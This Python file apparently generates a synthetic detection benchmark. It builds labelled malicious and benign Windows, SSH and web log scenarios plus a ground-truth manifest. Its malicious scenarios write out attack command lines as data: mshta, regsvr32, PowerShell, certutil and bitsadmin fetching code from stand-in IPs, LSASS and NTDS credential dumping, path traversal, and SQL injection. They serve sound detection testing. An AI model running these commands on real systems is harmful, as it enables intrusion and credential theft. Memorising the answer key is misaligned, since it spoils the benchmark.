"""Deterministic synthetic detection benchmark (FINAL LOCAL VS API EVALUATION).

The 45 scenarios here are the ground truth for measuring the rule engine, the ML detector, the
multi-agent investigation and the combined decision on data whose label is known by construction:

* ``alerting`` -- 12 malicious and 17 benign scenarios designed to trip the curated Sigma and
  threshold rules. The benign ones are *hard negatives*: administrators, backup jobs, vendor
  updaters and certificate tooling that use the same living-off-the-land binaries attackers do.
  Malicious and benign scenarios yield the same number of alerts, so precision is not flattered
  by class imbalance.
* ``rule_evasive`` -- 4 malicious scenarios no curated rule covers (a rule-engine miss by design).
* ``background`` -- 12 benign scenarios that must not alert.

Everything is rendered into the formats the real loaders read (Sysmon-style JSON lines, OpenSSH
syslog, Apache combined access logs). The log files carry no labels, scenario names or rationale;
those live only in the ``ground_truth.json`` manifest, which the pipeline under test never reads.
Addresses come from the RFC 5737 documentation ranges (or private ``10.`` space), domains end in
``.test``, and hosts and users come from ``config/assets.yaml``.
"""

from __future__ import annotations

import base64
import json
from datetime import UTC, datetime, timedelta
from pathlib import Path

from warden.models.synthetic_bench import (
    LOG_FILES,
    LogSource,
    ScenarioKind,
    ScenarioLabel,
    SyntheticBenchmark,
    SyntheticEvent,
    SyntheticScenario,
)

SSH_YEAR = 2026
BASE_START = datetime(2026, 10, 19, 8, 0, tzinfo=UTC)
SPACING = timedelta(minutes=30)
GROUND_TRUTH_FILE = "ground_truth.json"

SYS32 = "C:\\Windows\\System32\\"
PS_EXE = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
CMD = SYS32 + "cmd.exe"
EXPLORER = "C:\\Windows\\explorer.exe"
MSIEXEC = SYS32 + "msiexec.exe"
TASKENG = SYS32 + "taskeng.exe"
SVCHOST = SYS32 + "svchost.exe"
RUN_KEY = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
RUN_KEY_LM = "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
SYSTEM = "NT AUTHORITY\\SYSTEM"

R_NONINTERACTIVE = "Non Interactive PowerShell Process Spawned"
R_CRADLE = "PowerShell Download and Execution Cradles"
R_LSASS_KEYWORD = "LSASS Dump Keyword In CommandLine"
R_PROCDUMP = "Potential LSASS Process Dump Via Procdump"
R_RUNDLL32 = "Potentially Suspicious Rundll32 Activity"
R_CERTUTIL = "Suspicious Download Via Certutil.EXE"
R_CERTUTIL_IP = "Suspicious File Downloaded From Direct IP Via Certutil.EXE"
R_BITS = "File Download Via Bitsadmin"
R_BITS_IP = "Suspicious Download From Direct IP Via Bitsadmin"
R_REGSVR32 = "Scripting/CommandLine Process Spawned Regsvr32"
R_MSHTA = "Suspicious JavaScript Execution Via Mshta.EXE"
R_SCHTASKS = "Scheduled Task Creation Via Schtasks.EXE"
R_RUN_KEY = "Potential Persistence Attempt Via Run Keys Using Reg.EXE"
R_WEB_UA = "Suspicious User-Agents Related To Recon Tools"
R_WEB_TRAVERSAL = "Path Traversal Exploitation Attempts"
R_SSH_FAILED = "SSH Failed Password Attempt (WARDEN custom)"
R_SSH_BRUTE = "SSH brute force: 10 failed or invalid-user logins from one source in 5 minutes"


def _b64(text: str) -> str:
    return base64.b64encode(text.encode("utf-16-le")).decode("ascii")


def _proc(offset_s: int, image: str, command_line: str, parent: str, user: str) -> SyntheticEvent:
    return SyntheticEvent(
        source="sysmon",
        offset_s=offset_s,
        fields={
            "image": image,
            "command_line": command_line,
            "parent_image": parent,
            "user": user,
        },
    )


def _ssh(offset_s: int, outcome: str, user: str, src_ip: str, port: int) -> SyntheticEvent:
    method = "publickey" if outcome == "accepted_key" else "password"
    return SyntheticEvent(
        source="ssh",
        offset_s=offset_s,
        fields={
            "outcome": "accepted" if outcome.startswith("accepted") else outcome,
            "method": method,
            "user": user,
            "src_ip": src_ip,
            "port": str(port),
        },
    )


def _web(offset_s: int, src_ip: str, uri: str, agent: str, status: int = 200) -> SyntheticEvent:
    return SyntheticEvent(
        source="apache",
        offset_s=offset_s,
        fields={
            "src_ip": src_ip,
            "method": "GET",
            "uri": uri,
            "status": str(status),
            "agent": agent,
        },
    )


def _scenario(
    scenario_id: str,
    label: ScenarioLabel,
    kind: ScenarioKind,
    title: str,
    rationale: str,
    host: str,
    events: list[SyntheticEvent],
    rules: tuple[str, ...] = (),
    technique: str | None = None,
) -> SyntheticScenario:
    return SyntheticScenario(
        scenario_id=scenario_id,
        label=label,
        kind=kind,
        title=title,
        rationale=rationale,
        host=host,
        start=BASE_START,  # placeholder; _schedule assigns the real, spaced start
        events=tuple(events),
        expected_rules=rules,
        attack_technique=technique,
    )


def _malicious_alerting() -> list[SyntheticScenario]:
    def make(
        sid: str,
        title: str,
        why: str,
        host: str,
        events: list[SyntheticEvent],
        rules: tuple[str, ...],
        technique: str,
    ) -> SyntheticScenario:
        return _scenario(sid, "malicious", "alerting", title, why, host, events, rules, technique)

    return [
        make(
            "M01_mshta_remote_script",
            "mshta runs a remote script from the mail client",
            "mshta.exe fetches and runs a script from an external address, launched by Outlook.",
            "WS-EXEC-01",
            [
                _proc(
                    60,
                    SYS32 + "mshta.exe",
                    'mshta.exe javascript:a=GetObject("script:http://203.0.113.9/x.sct").Exec();close()',
                    "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
                    "CORP\\erin",
                )
            ],
            (R_MSHTA,),
            "T1218.005",
        ),
        make(
            "M02_lsass_comsvcs_minidump",
            "LSASS memory dumped through comsvcs.dll",
            "rundll32 calls comsvcs.dll MiniDump against a process id and writes a dump to Temp.",
            "WS-ENG-11",
            [
                _proc(0, SYS32 + "whoami.exe", "whoami.exe /groups", CMD, "CORP\\carol"),
                _proc(
                    90,
                    SYS32 + "rundll32.exe",
                    "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 "
                    "C:\\Windows\\Temp\\l.dmp full",
                    CMD,
                    "CORP\\carol",
                ),
            ],
            (R_RUNDLL32,),
            "T1003.001",
        ),
        make(
            "M03_regsvr32_remote_sct",
            "regsvr32 loads a remote scriptlet",
            "regsvr32 /i: pulls an SCT scriptlet from an external host through scrobj.dll.",
            "WS-HR-02",
            [
                _proc(
                    45,
                    SYS32 + "regsvr32.exe",
                    "regsvr32.exe /s /n /u /i:http://203.0.113.9/file.sct scrobj.dll",
                    CMD,
                    "CORP\\bob",
                )
            ],
            (R_REGSVR32,),
            "T1218.010",
        ),
        make(
            "M04_run_key_public_dir",
            "Run-key persistence pointing into the Public profile",
            "A user-writable Public directory binary is registered to start at every logon.",
            "WS-SALES-04",
            [
                _proc(
                    30,
                    SYS32 + "reg.exe",
                    f"reg.exe add {RUN_KEY} /v Updater /t REG_SZ /d C:\\Users\\Public\\x.exe",
                    CMD,
                    "CORP\\dave",
                )
            ],
            (R_RUN_KEY,),
            "T1547.001",
        ),
        make(
            "M05_powershell_bypass_public_script",
            "PowerShell runs a Public-directory script with the policy bypassed",
            "A contractor session runs an unsigned script from C:\\Users\\Public through cmd.",
            "WS-ENG-12",
            [
                _proc(
                    75,
                    PS_EXE,
                    "powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\Public\\x.ps1",
                    CMD,
                    "CORP\\helen",
                )
            ],
            (R_NONINTERACTIVE,),
            "T1059.001",
        ),
        make(
            "M06_powershell_download_cradle",
            "PowerShell download-and-execute cradle on the jump host",
            "IEX of a DownloadString from an external IP, run through cmd on a jump host.",
            "JUMP-01",
            [
                _proc(
                    50,
                    PS_EXE,
                    'powershell.exe -c "IEX (New-Object Net.WebClient)'
                    ".DownloadString('http://203.0.113.50/a.ps1')\"",
                    CMD,
                    "CORP\\grace",
                )
            ],
            (R_NONINTERACTIVE, R_CRADLE),
            "T1059.001",
        ),
        make(
            "M07_procdump_lsass",
            "procdump against lsass.exe on the domain controller",
            "A procdump copy outside System32 dumps LSASS to Windows\\Temp as the domain admin.",
            "DC01.example.corp",
            [
                _proc(
                    40,
                    "C:\\Tools\\procdump.exe",
                    "procdump.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp",
                    CMD,
                    "CORP\\admin_it",
                )
            ],
            (R_LSASS_KEYWORD, R_PROCDUMP),
            "T1003.001",
        ),
        make(
            "M08_certutil_download_ip",
            "certutil downloads an executable from a raw IP",
            "certutil -urlcache -split -f fetches payload.exe from an external IP into Public.",
            "WS-FIN-07",
            [
                _proc(
                    55,
                    SYS32 + "certutil.exe",
                    "certutil.exe -urlcache -split -f http://203.0.113.77/payload.exe "
                    "C:\\Users\\Public\\p.exe",
                    CMD,
                    "CORP\\alice",
                )
            ],
            (R_CERTUTIL, R_CERTUTIL_IP),
            "T1105",
        ),
        make(
            "M09_bitsadmin_download_ip",
            "bitsadmin pulls an executable from a raw IP on the file server",
            "A high-priority BITS job downloads x.exe from an external IP into C:\\Temp.",
            "SRV-FILE-01",
            [
                _proc(
                    35,
                    SYS32 + "bitsadmin.exe",
                    "bitsadmin /transfer j /download /priority high http://198.51.100.9/x.exe "
                    "C:\\Temp\\x.exe",
                    CMD,
                    "CORP\\grace",
                )
            ],
            (R_BITS, R_BITS_IP),
            "T1197",
        ),
        make(
            "M10_ssh_bruteforce_then_login",
            "SSH password guessing followed by a successful login",
            "Fourteen failed and invalid-user logins from one external IP, then a password login.",
            "SRV-DEV-01",
            [
                *[
                    _ssh(
                        4 * i,
                        "invalid_user" if i % 3 == 2 else "failed",
                        ("root", "root", "admin", "oracle", "test")[i % 5],
                        "203.0.113.9",
                        52000 + i,
                    )
                    for i in range(14)
                ],
                _ssh(75, "accepted", "carol", "203.0.113.9", 52090),
            ],
            (R_SSH_FAILED, R_SSH_BRUTE),
            "T1110",
        ),
        make(
            "M11_web_path_traversal",
            "Path traversal reads /etc/passwd through a download endpoint",
            "Repeated ../ sequences from an external IP pull system files through /download.",
            "unknown",
            [
                _web(10, "203.0.113.6", "/download?file=../../../../etc/passwd", "Mozilla/5.0"),
                _web(
                    40,
                    "203.0.113.6",
                    "/download?file=../../../../etc/shadow",
                    "Mozilla/5.0",
                    status=403,
                ),
                _web(
                    75,
                    "203.0.113.6",
                    "/download?file=../../../../var/www/config.php",
                    "Mozilla/5.0",
                ),
            ],
            (R_WEB_TRAVERSAL,),
            "T1190",
        ),
        make(
            "M12_web_sqlmap_scan",
            "sqlmap fingerprints and injects the search endpoint",
            "An external IP sends sqlmap-agent requests with injection payloads to /search.",
            "unknown",
            [
                _web(
                    5,
                    "203.0.113.5",
                    "/search?q=1%27%20OR%201=1--",
                    "sqlmap/1.7.2#stable (https://sqlmap.org)",
                ),
                _web(
                    20,
                    "203.0.113.5",
                    "/search?q=1%27%20AND%20SLEEP(5)--",
                    "sqlmap/1.7.2#stable (https://sqlmap.org)",
                ),
                _web(
                    45,
                    "203.0.113.5",
                    "/search?q=1%27%20UNION%20SELECT%20NULL,NULL--",
                    "sqlmap/1.7.2#stable (https://sqlmap.org)",
                    status=500,
                ),
            ],
            (R_WEB_UA,),
            "T1190",
        ),
    ]


def _benign_alerting() -> list[SyntheticScenario]:
    def make(
        sid: str,
        title: str,
        why: str,
        host: str,
        events: list[SyntheticEvent],
        rules: tuple[str, ...],
    ) -> SyntheticScenario:
        return _scenario(sid, "benign", "alerting", title, why, host, events, rules)

    return [
        make(
            "B01_sccm_encoded_inventory",
            "Configuration-management agent runs an encoded inventory command",
            "The SCCM client runs a fixed encoded Get-Service export into its own log directory.",
            "WS-SALES-04",
            [
                _proc(
                    60,
                    PS_EXE,
                    "powershell.exe -NoProfile -NonInteractive -EncodedCommand "
                    + _b64("Get-Service | Export-Csv C:\\Windows\\CCM\\Logs\\svc.csv"),
                    "C:\\Windows\\CCM\\CcmExec.exe",
                    SYSTEM,
                )
            ],
            (R_NONINTERACTIVE,),
        ),
        make(
            "B02_nightly_backup_script",
            "Scheduled nightly backup script",
            "The task scheduler starts the backup service account's own script from C:\\Scripts.",
            "SRV-BKP-01",
            [
                _proc(
                    30,
                    PS_EXE,
                    "powershell.exe -NonInteractive -File C:\\Scripts\\backup_nightly.ps1",
                    TASKENG,
                    "CORP\\svc_backup",
                )
            ],
            (R_NONINTERACTIVE,),
        ),
        make(
            "B03_vendor_patch_agent",
            "Vendor patch agent applies updates through PowerShell",
            "A patch agent in Program Files runs its own apply-updates script.",
            "SRV-MAIL-01",
            [
                _proc(
                    45,
                    PS_EXE,
                    "powershell.exe -NonInteractive -NoProfile -File "
                    "C:\\ProgramData\\Vendor\\Patch\\apply-updates.ps1",
                    "C:\\Program Files\\Vendor\\PatchAgent\\patchagent.exe",
                    SYSTEM,
                )
            ],
            (R_NONINTERACTIVE,),
        ),
        make(
            "B04_monitoring_agent_check",
            "Monitoring agent runs a disk-space check",
            "The monitoring agent runs its own bundled check script from its install directory.",
            "SRV-WEB-01",
            [
                _proc(
                    20,
                    PS_EXE,
                    'powershell.exe -NonInteractive -NoProfile -File "C:\\Program Files\\Monitoring'
                    '\\agent\\checks\\disk.ps1"',
                    "C:\\Program Files\\Monitoring\\agent\\agent.exe",
                    SYSTEM,
                )
            ],
            (R_NONINTERACTIVE,),
        ),
        make(
            "B05_certutil_crl_refresh",
            "certutil refreshes the internal CA revocation list",
            "certutil fetches root.crl from the internal PKI host, launched by the service host.",
            "SRV-FILE-01",
            [
                _proc(
                    50,
                    SYS32 + "certutil.exe",
                    "certutil.exe -urlcache -f http://pki.corp.example.test/crl/root.crl "
                    "C:\\Windows\\Temp\\root.crl",
                    SVCHOST,
                    SYSTEM,
                )
            ],
            (R_CERTUTIL,),
        ),
        make(
            "B06_bits_vendor_updater",
            "Vendor updater downloads its own patch over BITS",
            "The vendor's updater in Program Files pulls an MSI from the vendor's update host.",
            "WS-HR-02",
            [
                _proc(
                    25,
                    SYS32 + "bitsadmin.exe",
                    "bitsadmin /transfer winupdate /download /priority normal "
                    "https://updates.vendor.example.test/patch.msi "
                    "C:\\ProgramData\\Vendor\\patch.msi",
                    "C:\\Program Files\\Vendor\\updater.exe",
                    "CORP\\bob",
                )
            ],
            (R_BITS,),
        ),
        make(
            "B07_bits_wsus_driver_package",
            "Administrator stages a printer driver package from the internal update server",
            "An IT administrator downloads a driver cab from the internal update host.",
            "SRV-PRINT-01",
            [
                _proc(
                    70,
                    SYS32 + "bitsadmin.exe",
                    "bitsadmin /transfer drivers /download /priority normal "
                    "http://wsus.corp.example.test/drivers/printer.cab "
                    "C:\\ProgramData\\Drivers\\printer.cab",
                    CMD,
                    "CORP\\grace",
                )
            ],
            (R_BITS,),
        ),
        make(
            "B08_schtasks_nightly_backup_job",
            "Backup job registered as a scheduled task",
            "The backup service account registers its nightly job against its own backup script.",
            "SRV-BKP-01",
            [
                _proc(
                    40,
                    SYS32 + "schtasks.exe",
                    "schtasks /create /tn NightlyBackup /tr C:\\Backup\\backup.cmd /sc daily "
                    "/st 02:00 /ru SYSTEM",
                    CMD,
                    "CORP\\svc_backup",
                )
            ],
            (R_SCHTASKS,),
        ),
        make(
            "B09_schtasks_vendor_health_scan",
            "Vendor health scan scheduled on the finance database",
            "The database service account schedules the vendor's own weekly scan binary.",
            "DB-FIN-01",
            [
                _proc(
                    55,
                    SYS32 + "schtasks.exe",
                    'schtasks /create /tn "VendorHealthScan" /tr '
                    '"C:\\Program Files\\Vendor\\scan.exe" /sc weekly /ru SYSTEM',
                    CMD,
                    "CORP\\svc_sql",
                )
            ],
            (R_SCHTASKS,),
        ),
        make(
            "B10_run_key_vendor_tray",
            "Installer registers the vendor tray application",
            "msiexec registers the vendor tray binary from Program Files under the HKLM Run key.",
            "WS-HR-02",
            [
                _proc(
                    80,
                    SYS32 + "reg.exe",
                    f"reg.exe add {RUN_KEY_LM} /v VendorTray "
                    '/d "C:\\Program Files\\Vendor\\tray.exe"',
                    MSIEXEC,
                    SYSTEM,
                )
            ],
            (R_RUN_KEY,),
        ),
        make(
            "B11_run_key_vendor_sync",
            "Sync client registers itself for logon start",
            "The vendor sync client's installer adds its Program Files binary to the user Run key.",
            "WS-FIN-07",
            [
                _proc(
                    35,
                    SYS32 + "reg.exe",
                    f"reg.exe add {RUN_KEY} /v VendorSync /t REG_SZ "
                    '/d "C:\\Program Files\\Vendor\\sync.exe"',
                    MSIEXEC,
                    "CORP\\alice",
                ),
                _proc(
                    200,
                    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                    "chrome.exe --type=renderer",
                    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                    "CORP\\alice",
                ),
            ],
            (R_RUN_KEY,),
        ),
        make(
            "B12_rundll32_display_settings",
            "User opens the display control panel",
            "rundll32 hosts desk.cpl launched from the shell by the logged-on user.",
            "WS-SALES-04",
            [
                _proc(
                    65,
                    SYS32 + "rundll32.exe",
                    "rundll32.exe shell32.dll,Control_RunDLL desk.cpl",
                    EXPLORER,
                    "CORP\\dave",
                )
            ],
            (R_RUNDLL32,),
        ),
        make(
            "B13_rundll32_mouse_settings",
            "User opens the mouse control panel",
            "rundll32 hosts main.cpl launched from the shell by the logged-on user.",
            "WS-FIN-07",
            [
                _proc(
                    10,
                    SYS32 + "rundll32.exe",
                    "rundll32.exe shell32.dll,Control_RunDLL main.cpl",
                    EXPLORER,
                    "CORP\\alice",
                ),
                _proc(150, SYS32 + "ipconfig.exe", "ipconfig.exe /all", CMD, "CORP\\alice"),
            ],
            (R_RUNDLL32,),
        ),
        make(
            "B14_ssh_admin_mistyped_password",
            "Administrator mistypes a password twice then logs in",
            "Two failed password logins from an internal address, then a success for that user.",
            "JUMP-01",
            [
                _ssh(0, "failed", "grace", "10.0.5.20", 49211),
                _ssh(9, "failed", "grace", "10.0.5.20", 49213),
                _ssh(21, "accepted", "grace", "10.0.5.20", 49215),
            ],
            (R_SSH_FAILED,),
        ),
        make(
            "B15_ci_agent_build_script",
            "Build agent runs the packaging script",
            "The CI agent service runs the workspace's own packaging script on the dev server.",
            "SRV-DEV-01",
            [
                _proc(
                    90,
                    PS_EXE,
                    "powershell.exe -NonInteractive -NoProfile -File "
                    "C:\\Jenkins\\workspace\\build\\package.ps1",
                    "C:\\Program Files\\Jenkins\\agent\\jenkins-agent.exe",
                    "CORP\\svc_sql",
                )
            ],
            (R_NONINTERACTIVE,),
        ),
        make(
            "B16_schtasks_temp_cleanup",
            "Temp-folder cleanup job registered by an engineer",
            "An engineer schedules a daily cleanup of build temp files from the Scripts folder.",
            "SRV-DEV-01",
            [
                _proc(
                    30,
                    SYS32 + "schtasks.exe",
                    'schtasks /create /tn "TempCleanup" /tr "C:\\Scripts\\cleanup_temp.cmd" '
                    "/sc daily /st 03:30 /ru SYSTEM",
                    CMD,
                    "CORP\\frank",
                )
            ],
            (R_SCHTASKS,),
        ),
        make(
            "B17_ps_sccm_software_inventory",
            "Configuration-management agent exports installed software",
            "The SCCM client runs a fixed non-interactive export into its own working directory.",
            "WS-ENG-11",
            [
                _proc(
                    60,
                    PS_EXE,
                    "powershell.exe -NoProfile -NonInteractive -File "
                    "C:\\Windows\\CCM\\SystemTemp\\swinv.ps1",
                    "C:\\Windows\\CCM\\CcmExec.exe",
                    SYSTEM,
                )
            ],
            (R_NONINTERACTIVE,),
        ),
    ]


def _rule_evasive() -> list[SyntheticScenario]:
    def make(
        sid: str,
        title: str,
        why: str,
        host: str,
        events: list[SyntheticEvent],
        technique: str,
    ) -> SyntheticScenario:
        return _scenario(sid, "malicious", "rule_evasive", title, why, host, events, (), technique)

    return [
        make(
            "E01_local_admin_account_created",
            "A hidden local administrator account is created",
            "net.exe adds a local account to Administrators; no curated rule covers it.",
            "WS-FIN-07",
            [
                _proc(60, SYS32 + "net.exe", "net.exe user svc_update /add", CMD, "CORP\\alice"),
                _proc(
                    90,
                    SYS32 + "net.exe",
                    "net.exe localgroup administrators svc_update /add",
                    CMD,
                    "CORP\\alice",
                ),
            ],
            "T1136.001",
        ),
        make(
            "E02_wmic_remote_process_create",
            "WMIC starts a remote process on the file server",
            "wmic /node: spawns cmd on another host to stage data; no curated rule covers it.",
            "WS-ENG-12",
            [
                _proc(
                    45,
                    SYS32 + "wbem\\WMIC.exe",
                    'wmic.exe /node:SRV-FILE-01 process call create "cmd.exe /c copy data.zip '
                    'C:\\Temp\\"',
                    CMD,
                    "CORP\\helen",
                )
            ],
            "T1047",
        ),
        make(
            "E03_ntds_ifm_export",
            "ntdsutil exports the directory database",
            "An install-from-media export of NTDS from the domain controller; not curated.",
            "DC01.example.corp",
            [
                _proc(
                    50,
                    SYS32 + "ntdsutil.exe",
                    'ntdsutil.exe "ac i ntds" ifm "create full C:\\Temp\\x" q q',
                    CMD,
                    "CORP\\admin_it",
                )
            ],
            "T1003.003",
        ),
        make(
            "E04_web_union_select_extraction",
            "SQL injection by UNION SELECT through a normal-looking client",
            "A curl client extracts credentials with UNION SELECT; the agent string is not a "
            "recognised scanner so no curated rule fires.",
            "unknown",
            [
                _web(
                    15,
                    "203.0.113.8",
                    "/index.php?id=1+UNION+SELECT+username,password+FROM+users",
                    "curl/8.4.0",
                ),
                _web(
                    40,
                    "203.0.113.8",
                    "/index.php?id=1+UNION+SELECT+table_name,NULL+FROM+information_schema.tables",
                    "curl/8.4.0",
                ),
            ],
            "T1190",
        ),
    ]


def _background() -> list[SyntheticScenario]:
    def make(sid: str, title: str, host: str, events: list[SyntheticEvent]) -> SyntheticScenario:
        return _scenario(
            sid,
            "benign",
            "background",
            title,
            "Ordinary activity that matches no curated rule and must not alert.",
            host,
            events,
        )

    chrome = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
    return [
        make(
            "G01_browser_renderer",
            "Browser renderer process",
            "WS-SALES-04",
            [_proc(30, chrome, "chrome.exe --type=renderer", chrome, "CORP\\dave")],
        ),
        make(
            "G02_network_check",
            "User checks the network configuration",
            "WS-HR-02",
            [_proc(45, SYS32 + "ipconfig.exe", "ipconfig.exe /all", CMD, "CORP\\bob")],
        ),
        make(
            "G03_scheduled_task_query",
            "Engineer lists scheduled tasks",
            "WS-ENG-11",
            [
                _proc(
                    20,
                    SYS32 + "schtasks.exe",
                    "schtasks.exe /query /fo LIST",
                    CMD,
                    "CORP\\carol",
                )
            ],
        ),
        make(
            "G04_interactive_admin_shell",
            "Administrator opens an interactive PowerShell from the shell",
            "SRV-DEV-01",
            [_proc(55, PS_EXE, "powershell.exe -NoLogo", EXPLORER, "CORP\\frank")],
        ),
        make(
            "G05_certutil_file_hash",
            "Administrator hashes an installer before deploying it",
            "JUMP-01",
            [
                _proc(
                    35,
                    SYS32 + "certutil.exe",
                    "certutil.exe -hashfile C:\\Installers\\setup.exe SHA256",
                    CMD,
                    "CORP\\grace",
                )
            ],
        ),
        make(
            "G06_vendor_service_install",
            "Installer registers the vendor print service",
            "SRV-PRINT-01",
            [
                _proc(
                    65,
                    SYS32 + "sc.exe",
                    'sc.exe create VendorSvc binPath= "C:\\Program Files\\Vendor\\svc.exe" '
                    "start= auto",
                    MSIEXEC,
                    SYSTEM,
                )
            ],
        ),
        make(
            "G07_vendor_dll_registration",
            "Installer registers a vendor COM library silently",
            "WS-FIN-07",
            [
                _proc(
                    40,
                    SYS32 + "regsvr32.exe",
                    'regsvr32.exe /s "C:\\Program Files\\Vendor App\\vendorcom.dll"',
                    MSIEXEC,
                    "CORP\\alice",
                )
            ],
        ),
        make(
            "G08_group_membership_check",
            "Executive assistant session checks group membership",
            "WS-EXEC-01",
            [_proc(25, SYS32 + "whoami.exe", "whoami.exe /groups", CMD, "CORP\\erin")],
        ),
        make(
            "G09_backup_key_login",
            "Backup service account logs in with its key",
            "SRV-BKP-01",
            [_ssh(15, "accepted_key", "svc_backup", "10.0.5.31", 40122)],
        ),
        make(
            "G10_catalog_browse",
            "Internal client browses the product catalogue",
            "unknown",
            [_web(10, "10.0.1.23", "/products?sort=price&order=asc", "python-requests/2.31")],
        ),
        make(
            "G11_wiki_relative_link",
            "Wiki page with a relative title link",
            "unknown",
            [_web(20, "10.0.1.20", "/wiki/index.php?title=Docs/../Home", "Mozilla/5.0")],
        ),
        make(
            "G12_static_asset_path",
            "Static asset requested through a normalised path",
            "unknown",
            [_web(30, "10.0.1.20", "/app/../static/app.js", "Mozilla/5.0")],
        ),
    ]


def _schedule(groups: list[list[SyntheticScenario]]) -> tuple[SyntheticScenario, ...]:
    """Interleave the groups evenly (so no label clusters in time), then space every scenario
    ``SPACING`` apart from ``BASE_START``. Ordering is by relative position inside each group,
    ties broken by group order: deterministic, no randomness."""
    keyed: list[tuple[float, int, SyntheticScenario]] = []
    for rank, group in enumerate(groups):
        for index, scenario in enumerate(group):
            keyed.append(((index + 0.5) / len(group), rank, scenario))
    keyed.sort(key=lambda item: (item[0], item[1]))
    return tuple(
        scenario.model_copy(update={"start": BASE_START + SPACING * slot})
        for slot, (_, _, scenario) in enumerate(keyed)
    )


def build_benchmark() -> SyntheticBenchmark:
    return SyntheticBenchmark(
        scenarios=_schedule(
            [_malicious_alerting(), _benign_alerting(), _rule_evasive(), _background()]
        )
    )


# ---------------------------------------------------------------------------------- rendering


def _stamp(scenario: SyntheticScenario, event: SyntheticEvent) -> datetime:
    return scenario.start + timedelta(seconds=event.offset_s)


def _render_sysmon(scenario: SyntheticScenario, event: SyntheticEvent) -> str:
    stamp = _stamp(scenario, event).strftime("%Y-%m-%dT%H:%M:%SZ")
    channel = "Microsoft-Windows-Sysmon/Operational"
    return json.dumps(
        {
            "@timestamp": stamp,
            "host": scenario.host,
            "channel": channel,
            "event_code": "1",
            "EventID": 1,
            "Channel": channel,
            "Computer": scenario.host,
            "EventData": {
                "Image": event.fields["image"],
                "CommandLine": event.fields["command_line"],
                "ParentImage": event.fields["parent_image"],
                "User": event.fields["user"],
            },
        }
    )


def _render_ssh(scenario: SyntheticScenario, event: SyntheticEvent, pid: int) -> str:
    when = _stamp(scenario, event)
    head = f"{when.strftime('%b')} {when.day:2d} {when.strftime('%H:%M:%S')} {scenario.host}"
    outcome = event.fields["outcome"]
    method, user = event.fields["method"], event.fields["user"]
    where = f"from {event.fields['src_ip']} port {event.fields['port']} ssh2"
    if outcome == "accepted":
        message = f"Accepted {method} for {user} {where}"
    elif outcome == "invalid_user":
        message = f"Failed {method} for invalid user {user} {where}"
    else:
        message = f"Failed {method} for {user} {where}"
    return f"{head} sshd[{pid}]: {message}"


def _render_apache(scenario: SyntheticScenario, event: SyntheticEvent) -> str:
    when = _stamp(scenario, event).strftime("%d/%b/%Y:%H:%M:%S +0000")
    fields = event.fields
    return (
        f'{fields["src_ip"]} - - [{when}] "{fields["method"]} {fields["uri"]} HTTP/1.1" '
        f'{fields["status"]} 512 "-" "{fields["agent"]}"'
    )


def render_lines(bench: SyntheticBenchmark) -> dict[LogSource, list[str]]:
    """Raw log lines per source, in the order ``SyntheticBenchmark.event_owner`` numbers them."""
    lines: dict[LogSource, list[str]] = {"sysmon": [], "ssh": [], "apache": []}
    for number, scenario in enumerate(bench.scenarios_in_file_order()):
        for event in sorted(scenario.events, key=lambda e: e.offset_s):
            if event.source == "sysmon":
                lines["sysmon"].append(_render_sysmon(scenario, event))
            elif event.source == "ssh":
                lines["ssh"].append(_render_ssh(scenario, event, 2100 + number))
            else:
                lines["apache"].append(_render_apache(scenario, event))
    return lines


def write_benchmark(bench: SyntheticBenchmark, directory: Path) -> dict[str, Path]:
    """Write the three log files and ``ground_truth.json`` into ``directory`` (UTF-8, LF)."""
    directory.mkdir(parents=True, exist_ok=True)
    written: dict[str, Path] = {}
    for source, lines in render_lines(bench).items():
        path = directory / LOG_FILES[source]
        path.write_bytes(("\n".join(lines) + "\n").encode("utf-8"))
        written[LOG_FILES[source]] = path
    owner = bench.event_owner()
    manifest = {
        "note": "Ground truth for the synthetic benchmark. The pipeline under test never reads it.",
        "scenarios": [
            {
                "scenario_id": s.scenario_id,
                "label": s.label,
                "kind": s.kind,
                "title": s.title,
                "rationale": s.rationale,
                "host": s.host,
                "start": s.start.isoformat(),
                "attack_technique": s.attack_technique,
                "expected_rules": list(s.expected_rules),
                "event_ids": sorted(eid for eid, sid in owner.items() if sid == s.scenario_id),
            }
            for s in bench.scenarios_in_file_order()
        ],
    }
    path = directory / GROUND_TRUTH_FILE
    path.write_bytes((json.dumps(manifest, indent=2) + "\n").encode("utf-8"))
    written[GROUND_TRUTH_FILE] = path
    return written
